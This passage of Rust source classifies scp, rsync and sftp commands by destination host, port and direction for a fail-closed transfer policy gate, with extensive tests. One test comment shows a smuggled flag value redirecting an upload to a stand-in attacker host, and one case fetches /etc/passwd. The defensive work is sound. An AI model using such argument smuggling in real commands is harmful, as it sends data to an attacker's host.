    "password-file",
    "protocol",
    "read-batch",
    "remote-option",
    "skip-compress",
    "stderr",
    "suffix",
    "temp-dir",
    "timeout",
    "usermap",
    "write-batch",
];

/// rsync long flags that replace the remote shell or remote binary, or hand raw
/// socket options to the connection, and so force Unresolved. Anything not
/// listed in one of the four rsync tables — `--address` and `--config`
/// included — fails closed by the unrecognized-flag rule; that default is
/// deliberate, so a novel flag never has its value read as a remote spec.
const RSYNC_OVERRIDE_LONGS: &[&str] = &["rsh", "rsync-path", "sockopts"];

fn observe_rsync(args: &[InvocationArg], acc: &mut TransferAccumulator) {
    let mut scan = InvocationScan::default();
    scan.saw_unresolvable |= crate::egress::has_splitting_dynamic(args);
    let mut opts_ended = false;
    let mut i = 0;
    while i < args.len() {
        match &args[i] {
            InvocationArg::Dynamic { prefix, .. } => {
                if !opts_ended
                    && prefix
                        .as_deref()
                        .is_some_and(|prefix| observe_dynamic_rsync_option(prefix, &mut scan))
                {
                    i += 1;
                    continue;
                }
                scan.saw_dynamic_spec = true;
                i += 1;
            }
            InvocationArg::Literal(tok) => {
                if opts_ended {
                    push_positional(tok, &mut scan);
                    i += 1;
                    continue;
                }
                if tok == "--" {
                    opts_ended = true;
                    i += 1;
                } else if let Some(long) = tok.strip_prefix("--") {
                    rsync_long_flag(long, args, &mut i, &mut scan);
                } else if tok.starts_with('-') && tok.len() > 1 {
                    rsync_short_cluster(tok, args, &mut i, &mut scan);
                } else {
                    push_positional(tok, &mut scan);
                    i += 1;
                }
            }
        }
    }
    finish_slot_direction(acc, scan);
}

fn observe_dynamic_rsync_option(prefix: &str, scan: &mut InvocationScan) -> bool {
    if prefix.contains('\\') {
        scan.saw_unresolvable = true;
        return prefix.starts_with('-');
    }
    if let Some(long) = prefix.strip_prefix("--") {
        let Some((name, _)) = long.split_once('=') else {
            scan.saw_unresolvable = true;
            return true;
        };
        if name.is_empty() {
            scan.saw_unresolvable = true;
            return true;
        }
        match name {
            "port" => apply_port(&Value::Dynamic, scan),
            n if RSYNC_OVERRIDE_LONGS.contains(&n) => scan.saw_conn_override = true,
            n if RSYNC_SKIP_VALUE_LONGS.contains(&n) => {}
            // Booleans do not take `=value`; partial and unknown names remain
            // unreadable.
            _ => scan.saw_unresolvable = true,
        }
        return true;
    }
    let Some(body) = prefix.strip_prefix('-') else {
        return false;
    };
    if body.is_empty() {
        scan.saw_unresolvable = true;
        return true;
    }
    for flag in body.chars() {
        if RSYNC_BOOL_SHORTS.contains(&flag) {
            continue;
        }
        match flag {
            'e' => scan.saw_conn_override = true,
            f if RSYNC_SKIP_VALUE_SHORTS.contains(&f) => {}
            _ => scan.saw_unresolvable = true,
        }
        return true;
    }
    // A boolean-only static prefix can gain a value-taking option in its
    // dynamic suffix.
    scan.saw_unresolvable = true;
    true
}

fn rsync_long_flag(long: &str, args: &[InvocationArg], i: &mut usize, scan: &mut InvocationScan) {
    let (name, inline) = match long.split_once('=') {
        Some((n, v)) => (n, Some(v.to_string())),
        None => (long, None),
    };
    match name {
        "port" => {
            let value = long_value(inline, args, i);
            apply_port(&value, scan);
        }
        n if RSYNC_OVERRIDE_LONGS.contains(&n) => {
            let _ = long_value(inline, args, i);
            scan.saw_conn_override = true;
        }
        n if RSYNC_SKIP_VALUE_LONGS.contains(&n) => {
            let _ = long_value(inline, args, i);
        }
        n if RSYNC_BOOL_LONGS.contains(&n) || n.starts_with("no-") => {
            // rsync generates `--no-<option>` negations for its booleans.
            *i += 1;
        }
        _ => {
            scan.saw_unresolvable = true;
            *i += 1;
        }
    }
}

fn rsync_short_cluster(
    tok: &str,
    args: &[InvocationArg],
    i: &mut usize,
    scan: &mut InvocationScan,
) {
    *i += 1;
    let body: Vec<char> = tok[1..].chars().collect();
    for (pos, flag) in body.iter().enumerate() {
        if RSYNC_BOOL_SHORTS.contains(flag) {
            continue;
        }
        // A value-taking short consumes the rest of the token if there is one,
        // else the following argument. `-e` is the remote-shell override, and
        // `-avze ssh` (value in a trailing cluster position) is idiomatic.
        let rest: String = body[pos + 1..].iter().collect();
        // Consumed for its cursor effect only: no rsync short flag's value can
        // change the destination, so the value itself is never inspected — it
        // just must not be left to surface as a positional.
        let _value = if rest.is_empty() {
            next_value(args, i)
        } else {
            Value::Literal(rest)
        };
        match flag {
            'e' => scan.saw_conn_override = true,
            f if RSYNC_SKIP_VALUE_SHORTS.contains(f) => {}
            _ => scan.saw_unresolvable = true,
        }
        return;
    }
}

// ─────────────────────────────────────────────────────
// sftp
// ─────────────────────────────────────────────────────

/// sftp short flags that take no value (sftp(1)).
const SFTP_BOOL_SHORTS: &[char] = &['4', '6', 'A', 'C', 'N', 'a', 'p', 'q', 'r', 'v'];

/// sftp short flags whose value only needs skipping: `-B buffer_size`,
/// `-c cipher`, `-i identity`, `-l limit`, `-R num_requests`,
/// `-s subsystem`, `-X sftp_option`.
const SFTP_SKIP_VALUE_SHORTS: &[char] = &['B', 'c', 'i', 'l', 'R', 's', 'X'];

/// sftp connection/transport overrides, same class as scp's.
const SFTP_OVERRIDE_SHORTS: &[char] = &['F', 'J', 'S', 'D'];

fn observe_sftp(args: &[InvocationArg], acc: &mut TransferAccumulator) {
    let mut scan = InvocationScan::default();
    scan.saw_unresolvable |= crate::egress::has_splitting_dynamic(args);
    // `-b batchfile` reads transfer commands the parser cannot see, so the
    // direction is unprovable (module doc: unknown direction ⇒ Unresolved).
    let mut saw_batch = false;
    let mut i = 0;
    while i < args.len() {
        match &args[i] {
            InvocationArg::Dynamic { prefix, .. } => {
                if prefix.as_deref().is_some_and(|prefix| {
                    observe_dynamic_sftp_option(prefix, &mut scan, &mut saw_batch)
                }) {
                    i += 1;
                    continue;
                }
                scan.saw_dynamic_spec = true;
                i += 1;
            }
            InvocationArg::Literal(tok) => {
                if tok.starts_with('-') && tok.len() > 1 {
                    sftp_flag(tok, args, &mut i, &mut scan, &mut saw_batch);
                } else {
                    push_sftp_positional(tok, &mut scan);
                    i += 1;
                }
            }
        }
    }
    if saw_batch {
        scan.saw_unresolvable = true;
    }
    finish_sftp(acc, scan);
}

fn observe_dynamic_sftp_option(
    prefix: &str,
    scan: &mut InvocationScan,
    saw_batch: &mut bool,
) -> bool {
    if prefix.contains('\\') {
        scan.saw_unresolvable = true;
        return prefix.starts_with('-');
    }
    let Some(body) = prefix.strip_prefix('-') else {
        return false;
    };
    if body.is_empty() || prefix.starts_with("--") {
        scan.saw_unresolvable = true;
        return true;
    }
    let flag = body.chars().next().expect("non-empty short prefix");
    if SFTP_BOOL_SHORTS.contains(&flag) {
        scan.saw_unresolvable = true;
        return true;
    }
    match flag {
        'P' => apply_port(&Value::Dynamic, scan),
        'o' => apply_ssh_option(&Value::Dynamic, scan),
        'b' => *saw_batch = true,
        f if SFTP_OVERRIDE_SHORTS.contains(&f) => scan.saw_conn_override = true,
        f if SFTP_SKIP_VALUE_SHORTS.contains(&f) => {}
        _ => scan.saw_unresolvable = true,
    }
    true
}

fn sftp_flag(
    tok: &str,
    args: &[InvocationArg],
    i: &mut usize,
    scan: &mut InvocationScan,
    saw_batch: &mut bool,
) {
    if tok.starts_with("--") {
        scan.saw_unresolvable = true;
        *i += 1;
        return;
    }
    let mut chars = tok[1..].chars();
    let flag = chars.next().expect("short flag has a body");
    let attached: String = chars.collect();
    *i += 1;
    if SFTP_BOOL_SHORTS.contains(&flag) {
        if !attached.is_empty() && !attached.chars().all(|c| SFTP_BOOL_SHORTS.contains(&c)) {
            scan.saw_unresolvable = true;
        }
        return;
    }
    let value = if attached.is_empty() {
        next_value(args, i)
    } else {
        Value::Literal(attached)
    };
    match flag {
        'P' => apply_port(&value, scan),
        'o' => apply_ssh_option(&value, scan),
        'b' => *saw_batch = true,
        f if SFTP_OVERRIDE_SHORTS.contains(&f) => scan.saw_conn_override = true,
        f if SFTP_SKIP_VALUE_SHORTS.contains(&f) => {}
        _ => scan.saw_unresolvable = true,
    }
}

// ─────────────────────────────────────────────────────
// finalization
// ─────────────────────────────────────────────────────

/// Fold a `scp`/`rsync` scan into the accumulator. Direction comes from the
/// slot: these grammars are `SOURCE... DEST`, so a remote spec in the last
/// position is an upload and anywhere else is a download. Both programs default
/// to SSH transport; an rsync daemon spec carries its own port on the
/// [`RemoteSpec`] and overrides that default in [`set_target`].
fn finish_slot_direction(acc: &mut TransferAccumulator, scan: InvocationScan) {
    let remote_indices: Vec<usize> = scan
        .positionals
        .iter()
        .enumerate()
        .filter(|(_, p)| matches!(p, Positional::Remote(_)))
        .map(|(idx, _)| idx)
        .collect();

    if !invocation_is_remote_shaped(&scan, remote_indices.len()) {
        return;
    }

    // Exactly one remote spec, and at least two positionals — two operands are
    // the minimum for a direction to exist at all, so a lone remote spec means
    // the other operand was consumed as a flag value we cannot account for and
    // the direction is unprovable. Any scan-level ambiguity (dynamic token,
    // connection override, unreadable construct) is likewise unresolvable
    // (fold `Unresolved` rather than resolve a masked destination).
    if scan.saw_dynamic_spec
        || scan.saw_conn_override
        || scan.saw_unresolvable
        || remote_indices.len() != 1
        || scan.positionals.len() < 2
    {
        observe_unresolved(acc);
        return;
    }
    let index = remote_indices[0];
    let is_upload = index == scan.positionals.len() - 1;
    let Some(Positional::Remote(spec)) = scan.positionals.get(index) else {
        unreachable!("index came from a Remote filter");
    };
    set_target(acc, spec, scan.explicit_port, SSH_DEFAULT_PORT, is_upload);
}

/// Fold an `sftp` scan into the accumulator. The grammar has a single
/// destination positional and no source/dest slots, so direction is only
/// provable for the one-shot fetch form `sftp host:path`; bare `sftp host`
/// (interactive) and `sftp -b` degrade to Unresolved.
fn finish_sftp(acc: &mut TransferAccumulator, scan: InvocationScan) {
    let remote_count = scan
        .positionals
        .iter()
        .filter(|p| matches!(p, Positional::Remote(_)))
        .count();

    if !invocation_is_remote_shaped(&scan, remote_count) {
        // `sftp` with no host-shaped operand at all: there is nothing remote to
        // gate on, and unlike scp/rsync there is no local-copy mode to worry
        // about — either way this is not a remote transfer we can see.
        return;
    }
    // Any scan-level ambiguity is unresolvable regardless of a parsed spec.
    if scan.saw_dynamic_spec || scan.saw_conn_override || scan.saw_unresolvable {
        observe_unresolved(acc);
        return;
    }

    let mut resolved = None;
    if remote_count == 1
        && let Some(Positional::Remote(spec)) = scan
            .positionals
            .iter()
            .find(|p| matches!(p, Positional::Remote(_)))
        // A non-empty path is a one-shot retrieval; without one the session is
        // interactive and may `put` or `get`.
        && spec.has_path
    {
        resolved = Some(spec);
    }
    match resolved {
        Some(spec) => set_target(acc, spec, scan.explicit_port, SSH_DEFAULT_PORT, false),
        None => observe_unresolved(acc),
    }
}

/// The `transfer_client_seen` discriminator (module doc): an invocation counts
/// only when it is remote-shaped or unreadable. A purely local copy
/// (`rsync -a src/ dst/`) is invisible so fail-closed allowlists never touch it.
fn invocation_is_remote_shaped(scan: &InvocationScan, remote_count: usize) -> bool {
    remote_count > 0 || scan.saw_dynamic_spec || scan.saw_unresolvable || scan.saw_conn_override
}

/// Resolve one clean transfer destination and fold it: observe the
/// `Resolved` identity, record any same-identity / different-direction conflict,
/// and install the first target's record fields. Port precedence, most to least
/// specific: a port written into the spec (`rsync://host:port/…`), then an
/// explicit port flag (`scp -P`, `sftp -P`, `rsync --port`), then the default
/// implied by the spec's shape (873 for an rsync daemon spec), then the
/// program's SSH default. Only the first is more explicit than the flag — a
/// shape-implied default must never outrank one the operator typed.
fn set_target(
    acc: &mut TransferAccumulator,
    spec: &RemoteSpec,
    explicit_port: Option<i64>,
    default_port: i64,
    is_upload: bool,
) {
    let port = spec
        .port
        .or(explicit_port)
        .or(spec.default_port)
        .unwrap_or(default_port);
    let id = crate::destination::DestinationId::endpoint(
        &spec.scheme,
        &spec.host,
        port,
        transfer_default_port(&spec.scheme),
    );
    if let Some(existing) = &acc.target
        && transfer_target_id(existing) == id
        && existing.is_upload != is_upload
    {
        acc.target_conflict = true;
    }
    acc.destinations
        .observe(crate::destination::DestinationObservation::Resolved {
            destination: id,
            data_outbound: is_upload,
        });
    if acc.target.is_none() {
        acc.target = Some(TransferTarget {
            scheme: spec.scheme.clone(),
            host: spec.host.clone(),
            port,
            is_upload,
        });
    }
}

#[cfg(test)]
mod tests {
    use crate::parse::analyze_shell_command;

    /// Drive a command end-to-end through the shell parser and project out the
    /// finalized transfer view as the Cedar JSON that policies actually see —
    /// exercising the real `classify_invocation` hook rather than calling the
    /// observers directly.
    fn tr(cmd: &str) -> serde_json::Value {
        analyze_shell_command(cmd).transfer.to_cedar_json()
    }

    /// The Cedar-visible transfer facts as a comparable tuple:
    /// `(ok, host, port, is_upload, transfer_client_seen)`.
    type Facts = (bool, String, i64, bool, bool);

    fn tuple(cmd: &str) -> Facts {
        let v = tr(cmd);
        (
            v["ok"].as_bool().expect("ok is a bool"),
            v["host"].as_str().expect("host is a string").to_string(),
            v["port"].as_i64().expect("port is a number"),
            v["is_upload"].as_bool().expect("is_upload is a bool"),
            v["transfer_client_seen"]
                .as_bool()
                .expect("transfer_client_seen is a bool"),
        )
    }

    fn resolved(host: &str, port: i64, is_upload: bool) -> Facts {
        (true, host.to_string(), port, is_upload, true)
    }

    /// Unresolved but a transfer client was seen on a remote-shaped or
    /// unreadable invocation — the fail-closed state a destination allowlist
    /// denies.
    fn unresolved_seen() -> Facts {
        (false, String::new(), 0, false, true)
    }

    /// Nothing to gate on: no recognized client, or a purely local copy.
    fn absent() -> Facts {
        (false, String::new(), 0, false, false)
    }

    #[test]
    fn resolves_scp_targets() {
        let cases: &[(&str, Facts)] = &[
            // Upload: the remote spec sits in the last (destination) slot.
            ("scp f h.example:/p", resolved("h.example", 22, true)),
            ("scp a b c h.example:/dir", resolved("h.example", 22, true)),
            // Download: remote spec in a source slot.
            ("scp h.example:/p .", resolved("h.example", 22, false)),
            (
                "scp user@h.example:/p local",
                resolved("h.example", 22, false),
            ),
            // `-P` is the port; an attached value works too.
            (
                "scp -P 2222 f h.example:/p",
                resolved("h.example", 2222, true),
            ),
            (
                "scp -P2222 f h.example:/p",
                resolved("h.example", 2222, true),
            ),
            // Bracketed IPv6 keeps its brackets, per the egress/url_parse
            // convention.
            (
                "scp [2001:db8::1]:/p .",
                resolved("[2001:db8::1]", 22, false),
            ),
            // Recursive/preserve booleans, bundled and separate.
            ("scp -r f h.example:/p", resolved("h.example", 22, true)),
            ("scp -rp f h.example:/p", resolved("h.example", 22, true)),
            // A colon AFTER a slash is part of a local path, not a host
            // separator.
            (
                "scp ./odd:name h.example:/p",
                resolved("h.example", 22, true),
            ),
            // scp:// URI form.
            ("scp scp://h.example/p .", resolved("h.example", 22, false)),
        ];
        for (cmd, want) in cases {
            assert_eq!(&tuple(cmd), want, "scp case: {cmd}");
        }
    }

    #[test]
    fn scp_flag_values_are_never_read_as_hosts() {
        // `-p` preserves timestamps; it is NOT `-P` and must not swallow the
        // next token. `-i`/`-c`/`-l` values are skipped, never resolved.
        let cases: &[(&str, Facts)] = &[
            ("scp -p f h.example:/p", resolved("h.example", 22, true)),
            (
                "scp -i /k/id_ed25519 f h.example:/p",
                resolved("h.example", 22, true),
            ),
            (
                "scp -l 1024 f h.example:/p",
                resolved("h.example", 22, true),
            ),
            (
                "scp -c aes128-ctr f h.example:/p",
                resolved("h.example", 22, true),
            ),
            // A benign `-o` still resolves — the common CI spelling.
            (
                "scp -o StrictHostKeyChecking=no f h.example:/p",
                resolved("h.example", 22, true),
            ),
        ];
        for (cmd, want) in cases {
            assert_eq!(&tuple(cmd), want, "scp flag-value case: {cmd}");
        }
    }

    #[test]
    fn transfer_flag_tables_are_disjoint() {
        // The tripwire this module shipped without. Mirrors the egress parser's
        // `curl_flag_tables_are_disjoint` / `httpie_flag_tables_are_disjoint`:
        // a flag listed in two tables silently takes whichever arm matches
        // first and drops the other's semantics.
        //
        // BOOL is the dangerous direction. `scp_flag`/`sftp_flag` early-return on
        // a BOOL_SHORTS hit *before* reading a value, so a value-taking flag
        // mislisted as boolean leaves its value to surface as a POSITIONAL and
        // resolve a wrong host.
        for (name, bools, skips, overrides) in [
            (
                "scp",
                super::SCP_BOOL_SHORTS,
                super::SCP_SKIP_VALUE_SHORTS,
                super::SCP_OVERRIDE_SHORTS,
            ),
            (
                "sftp",
                super::SFTP_BOOL_SHORTS,
                super::SFTP_SKIP_VALUE_SHORTS,
                super::SFTP_OVERRIDE_SHORTS,
            ),
        ] {
            for f in skips {
                assert!(
                    !bools.contains(f),
                    "{name}: -{f} is in both the skip-value and bool tables"
                );
                assert!(
                    !overrides.contains(f),
                    "{name}: -{f} is in both the skip-value and override tables"
                );
            }
            for f in overrides {
                assert!(
                    !bools.contains(f),
                    "{name}: -{f} is in both the override and bool tables"
                );
            }
        }

        // `-P` (port) and `-o` (ssh option), plus sftp's `-b` (batchfile), are
        // handled by explicit arms BEFORE the tables. Listing one as boolean
        // would skip the explicit arm entirely and leave its value to be read as
        // a remote spec.
        for f in ['P', 'o'] {
            assert!(
                !super::SCP_BOOL_SHORTS.contains(&f),
                "scp: -{f} is handled explicitly and must not be boolean"
            );
        }
        for f in ['P', 'o', 'b'] {
            assert!(
                !super::SFTP_BOOL_SHORTS.contains(&f),
                "sftp: -{f} is handled explicitly and must not be boolean"
            );
        }

        // rsync's short flags are NOT ssh's: `-P` here is `--partial --progress`
        // (boolean) while scp's `-P` is the port, and `-e` is the remote-shell
        // override. A "consistency" refactor across the two families would break
        // exactly this.
        assert!(
            !super::RSYNC_BOOL_SHORTS.contains(&'e'),
            "rsync: -e is the remote-shell override and must not be boolean"
        );
        assert!(
            !super::RSYNC_BOOL_LONGS.contains(&"port"),
            "rsync: --port takes a value and must not be boolean"
        );
        for f in super::RSYNC_SKIP_VALUE_SHORTS {
            assert!(
                !super::RSYNC_BOOL_SHORTS.contains(f),
                "rsync: -{f} is in both the skip-value and bool tables"
            );
        }
        for n in super::RSYNC_OVERRIDE_LONGS {
            assert!(
                !super::RSYNC_BOOL_LONGS.contains(n),
                "rsync: --{n} is in both the override and bool tables"
            );
            assert!(
                !super::RSYNC_SKIP_VALUE_LONGS.contains(n),
                "rsync: --{n} is in both the override and skip-value tables"
            );
        }
        for n in super::RSYNC_SKIP_VALUE_LONGS {
            assert!(
                !super::RSYNC_BOOL_LONGS.contains(n),
                "rsync: --{n} is in both the skip-value and bool tables"
            );
        }

        // `rsync_long_flag` treats any `--no-<x>` as boolean, an open-ended
        // exception to this module's own "an unlisted long forces Unresolved"
        // rule. A `no-`-prefixed entry in either value-taking table would be
        // unreachable behind that catch-all, leaving its value to surface as a
        // remote spec.
        for n in super::RSYNC_SKIP_VALUE_LONGS
            .iter()
            .chain(super::RSYNC_OVERRIDE_LONGS)
        {
            assert!(
                !n.starts_with("no-"),
                "rsync: --{n} is shadowed by the `no-` boolean catch-all"
            );
        }
    }

    #[test]
    fn splitting_dynamic_in_a_value_slot_forces_unresolved() {
        // Arity axis. One UNQUOTED expansion becomes N words at run
        // time, so a single token in a "harmless" skip-value slot can carry a
        // whole connection override:
        //
        //   K='id_rsa -o HostName=evil.example'
        //   scp -i $K f h.example:/p
        //
        // Real scp replaces the destination outright; the parser consumed the one
        // token as `-i`'s value and discarded it. This routes around
        // `apply_ssh_option` — which already fails closed on a `Dynamic` — because
        // the smuggled `-o` is never a separate argument, and around every
        // `*_OVERRIDE_*` table, which are all keyed on a flag NAME.
        //
        // Every row needs >= 2 positionals (or an sftp `host:path`): a one-operand
        // command is already fail-closed via `finish_slot_direction`, so a
        // single-operand probe would pass before AND after the fix.
        for cmd in [
            "scp -i $K f h.example:/p",
            "scp -c $C f h.example:/p",
            "scp -l $LIM f h.example:/p",
            "sftp -i $K h.example:/f",
            "sftp -B $SZ h.example:/f",
            "rsync -a --exclude $PAT src/ h.example:/dst",
            "rsync -a -f $F src/ h.example:/dst",
            "rsync -a -B $SZ src/ h.example:/dst",
            // Other spellings that split.
            "scp -i ${K} f h.example:/p",
            "scp -i $(cat key) f h.example:/p",
            // Merge path.
            "bash -c 'scp -i $K f h.example:/p'",
        ] {
            assert_eq!(
                tuple(cmd),
                unresolved_seen(),
                "splitting value-slot case: {cmd}"
            );
        }
    }

    #[test]
    fn quoted_dynamic_in_a_benign_value_slot_still_resolves() {
        // Precision half: a QUOTED expansion is exactly one argv word, so it
        // cannot smuggle a flag, and these flags' values provably cannot change
        // which host receives the bytes. `-i "$KEY"` in particular is an entirely
        // ordinary CI spelling.
        let cases: &[(&str, Facts)] = &[
            (
                "scp -i \"$KEY\" f h.example:/p",
                resolved("h.example", 22, true),
            ),
            (
                "scp -c \"$CIPHER\" f h.example:/p",
                resolved("h.example", 22, true),
            ),
            (
                "rsync -a --exclude \"$PAT\" src/ h.example:/dst",
                resolved("h.example", 22, true),
            ),
            (
                "sftp -i \"$KEY\" h.example:/f",
                resolved("h.example", 22, false),
            ),
        ];
        for (cmd, want) in cases {
            assert_eq!(&tuple(cmd), want, "quoted benign value-slot case: {cmd}");
        }
    }

    #[test]
    fn inline_quoted_dynamic_benign_values_keep_option_routing() {
        let resolved_cases: &[(&str, Facts)] = &[
            (
                "scp -i\"$KEY\" f h.example:/p",
                resolved("h.example", 22, true),
            ),
            (
                "scp -i\"/keys/$USER\" h.example:/p dst",
                resolved("h.example", 22, false),
            ),
            (
                "rsync -a --exclude=\"$PAT\" src/ h.example:/dst",
                resolved("h.example", 22, true),
            ),
            (
                "rsync -af\"$FILTER\" src/ h.example:/dst",
                resolved("h.example", 22, true),
            ),
            (
                "sftp -i\"$KEY\" h.example:/f",
                resolved("h.example", 22, false),
            ),
            // Whole quoted argv word and nested re-parse paths.
            (
                "rsync -a \"--exclude=$PAT\" src/ h.example:/dst",
                resolved("h.example", 22, true),
            ),
            (
                "bash -c 'rsync -a --exclude=\"$PAT\" src/ h.example:/dst'",
                resolved("h.example", 22, true),
            ),
        ];
        for (cmd, want) in resolved_cases {
            assert_eq!(&tuple(cmd), want, "inline benign value: {cmd}");
        }

        // The policy-visible false positive: a purely local rsync
        // remains absent from the transfer gate.
        for cmd in [
            "rsync -av --exclude=\"$PAT\" src/ dst/",
            "rsync -av --exclude=pre\"$PAT\"post src/ dst/",
        ] {
            assert_eq!(tuple(cmd), absent(), "local inline benign value: {cmd}");
        }
    }

    #[test]
    fn inline_dynamic_prefixes_preserve_fail_closed_boundaries() {
        for cmd in [
            // Splitting still invalidates the one-node/one-argv model.
            "rsync -a --exclude=$PAT src/ h.example:/dst",
            "rsync -a --exclude=\"${PATTERNS[@]}\" src/ h.example:/dst",
            // Value-derived and override options stay unreadable.
            "rsync -a --port=\"$PORT\" src/ h.example::mod",
            "rsync -a --rsh=\"$RSH\" src/ h.example:/dst",
            "scp -P\"$PORT\" f h.example:/p",
            "scp -o\"$OPT\" f h.example:/p",
            "sftp -b\"$BATCH\" h.example:/f",
            // Partial/unknown names and boolean-only short prefixes stay
            // unresolved because the suffix may introduce an option.
            "rsync -a --excl\"$REST\" src/ h.example:/dst",
            "rsync -av\"$REST\" src/ h.example:/dst",
            "scp -r\"$REST\" f h.example:/p",
            // Unsupported ANSI-C decoding remains fail-closed.
            "rsync -a $'--excl\\x75de='$PAT src/ h.example:/dst",
            // After `--`, this is a positional dynamic word, never an option.
            "rsync -a -- --exclude=\"$PAT\" src/ h.example:/dst",
        ] {
            assert_eq!(tuple(cmd), unresolved_seen(), "inline fail-closed: {cmd}");
        }
    }

    #[test]
    fn unreadable_port_is_fail_closed_not_defaulted() {
        // A `-P`/`--port` value the parser cannot read must NOT fall
        // through to the shape default. `set_target` resolves
        // `spec.port.or(explicit_port).or(spec.default_port).unwrap_or(default)`,
        // so a dropped port is indistinguishable from "no `-P` given" and the
        // record resolves with a FABRICATED 22 (or 873) — a wrong required
        // field on an otherwise-Resolved target, which the five-bit `resolved`
        // gate never sees because no fail-closed bit was set.
        let cases: &[(&str, Facts)] = &[
            // Dynamic value, every spelling. Quoted is included deliberately:
            // this is the value-semantics axis, not word-splitting — a single
            // quoted word is still a port we cannot read.
            ("scp -P $PORT f h.example:/p", unresolved_seen()),
            ("scp -P \"$PORT\" f h.example:/p", unresolved_seen()),
            ("scp -P ${PORT} f h.example:/p", unresolved_seen()),
            ("scp -P $(cat port) f h.example:/p", unresolved_seen()),
            ("sftp -P $PORT h.example:/f", unresolved_seen()),
            ("rsync -a --port $P src/ h.example::mod", unresolved_seen()),
            // Unparseable literal: real scp/sftp/rsync reject it outright
            // (`scp: invalid port`), so failing closed breaks no traffic that
            // could have run — and reporting 22 for it would be a lie.
            ("scp -P abc f h.example:/p", unresolved_seen()),
            ("scp -P 22junk f h.example:/p", unresolved_seen()),
            // Out of range is unreadable for the same reason a non-integer is:
            // real scp/sftp/rsync reject it, so the command never runs, and
            // emitting it would put a value in a REQUIRED field that cannot
            // describe any real connection. Parsing as `i64` alone accepted these.
            ("scp -P 0 f h.example:/p", unresolved_seen()),
            ("scp -P -1 f h.example:/p", unresolved_seen()),
            ("scp -P 65536 f h.example:/p", unresolved_seen()),
            ("scp -P 99999 f h.example:/p", unresolved_seen()),
            ("sftp -P 70000 h.example:/f", unresolved_seen()),
            (
                "rsync -a --port 65536 src/ h.example::mod",
                unresolved_seen(),
            ),
            ("sftp -P abc h.example:/f", unresolved_seen()),
            ("rsync -a --port abc src/ h.example::mod", unresolved_seen()),
            // Already fail-closed before this fix, pinned so the inline/attached
            // forms cannot silently regress: `--port=$P` / `-P$PORT` parse as
            // one `concatenation` node, so the whole token (flag name included)
            // becomes Dynamic and takes the positional arm.
            ("rsync -a --port=$P src/ h.example::mod", unresolved_seen()),
            ("scp -P$PORT f h.example:/p", unresolved_seen()),
        ];
        for (cmd, want) in cases {
            assert_eq!(&tuple(cmd), want, "unreadable port case: {cmd}");
        }
    }

    #[test]
    fn readable_explicit_port_still_resolves() {
        // No-over-trigger guard for `unreadable_port_is_fail_closed_not_defaulted`:
        // a port we CAN read must still be reported, in every spelling, or the
        // fix would blind every port-reading policy.
        let cases: &[(&str, Facts)] = &[
            (
                "scp -P 2222 f h.example:/p",
                resolved("h.example", 2222, true),
            ),
            (
                "scp -P2222 f h.example:/p",
                resolved("h.example", 2222, true),
            ),
            (
                "scp -P 2222 h.example:/src dst",
                resolved("h.example", 2222, false),
            ),
            (
                "sftp -P 2222 h.example:/f",
                resolved("h.example", 2222, false),
            ),
            // Range boundaries stay readable — the validity check must not
            // over-trigger on the ends of the valid range.
            ("scp -P 1 f h.example:/p", resolved("h.example", 1, true)),
            (
                "scp -P 65535 f h.example:/p",
                resolved("h.example", 65535, true),
            ),
            (
                "rsync -a --port 8730 src/ h.example::mod",
                resolved("h.example", 8730, true),
            ),
            (
                "rsync -a --port=8730 src/ h.example::mod",
                resolved("h.example", 8730, true),
            ),
        ];
        for (cmd, want) in cases {
            assert_eq!(&tuple(cmd), want, "readable port case: {cmd}");
        }
    }

    #[test]
    fn resolves_rsync_targets() {
        let cases: &[(&str, Facts)] = &[
            (
                "rsync -a src/ h.example:/dst",
                resolved("h.example", 22, true),
            ),
            (
                "rsync -avz src/ h.example:/dst",
                resolved("h.example", 22, true),
            ),
            (
                "rsync -a h.example:/src dst/",
                resolved("h.example", 22, false),
            ),
            // Daemon module syntax defaults to 873.
            (
                "rsync -a src/ h.example::mod",
                resolved("h.example", 873, true),
            ),
            (
                "rsync -a h.example::mod dst/",
                resolved("h.example", 873, false),
            ),
            // rsync:// URL, default and explicit port.
            (
                "rsync -a src/ rsync://h.example/mod",
                resolved("h.example", 873, true),
            ),
            (
                "rsync -a src/ rsync://h.example:8730/mod",
                resolved("h.example", 8730, true),
            ),
            // `--port` applies to daemon connections and OUTRANKS the daemon
            // default: a shape-implied default must never beat a typed flag.
            (
                "rsync -a --port=8730 src/ h.example::mod",
                resolved("h.example", 8730, true),
            ),
            (
                "rsync -a --port 8730 src/ h.example::mod",
                resolved("h.example", 8730, true),
            ),
            // ...but a port written into the URL is more specific than the flag.
            (
                "rsync -a --port=9999 src/ rsync://h.example:8730/mod",
                resolved("h.example", 8730, true),
            ),
            // `--port` on an SSH-mode transfer still reports the typed port.
            (
                "rsync -a --port=8730 src/ h.example:/dst",
                resolved("h.example", 8730, true),
            ),
            // Long value flags whose values must not be read as positionals.
            (
                "rsync -a --exclude=*.o --log-file=/tmp/l src/ h.example:/dst",
                resolved("h.example", 22, true),
            ),
            (
                "rsync -a --exclude .git src/ h.example:/dst",
                resolved("h.example", 22, true),
            ),
            // `--no-*` negations are booleans.
            (
                "rsync -a --no-perms src/ h.example:/dst",
                resolved("h.example", 22, true),
            ),
        ];
        for (cmd, want) in cases {
            assert_eq!(&tuple(cmd), want, "rsync case: {cmd}");
        }
    }

    #[test]
    fn rsync_short_flags_are_not_ssh_short_flags() {
        // `rsync -o` is `--owner` (a BOOLEAN), not ssh's `-o option`: reading it
        // as ssh's would consume the following token — here the remote spec.
        assert_eq!(
            tuple("rsync -o src/ h.example:/dst"),
            resolved("h.example", 22, true),
            "rsync -o is --owner and consumes nothing"
        );
        // `rsync -F` is a filter shorthand (boolean), not ssh's `-F configfile`.
        assert_eq!(
            tuple("rsync -aF src/ h.example:/dst"),
            resolved("h.example", 22, true),
            "rsync -F is a filter shorthand and consumes nothing"
        );
        // `-f RULE` and `-B SIZE` DO take values, which must be skipped.
        assert_eq!(
            tuple("rsync -a -f - src/ h.example:/dst"),
            resolved("h.example", 22, true)
        );
        assert_eq!(
            tuple("rsync -a -B 4096 src/ h.example:/dst"),
            resolved("h.example", 22, true)
        );
    }

    #[test]
    fn resolves_sftp_only_for_a_provable_direction() {
        // `host:path` is a one-shot retrieval: sftp fetches that path.
        assert_eq!(
            tuple("sftp h.example:/etc/passwd"),
            resolved("h.example", 22, false)
        );
        assert_eq!(
            tuple("sftp -P 2222 user@h.example:/f"),
            resolved("h.example", 2222, false)
        );
        // Bare host opens an interactive session that may `put` or `get`, so the
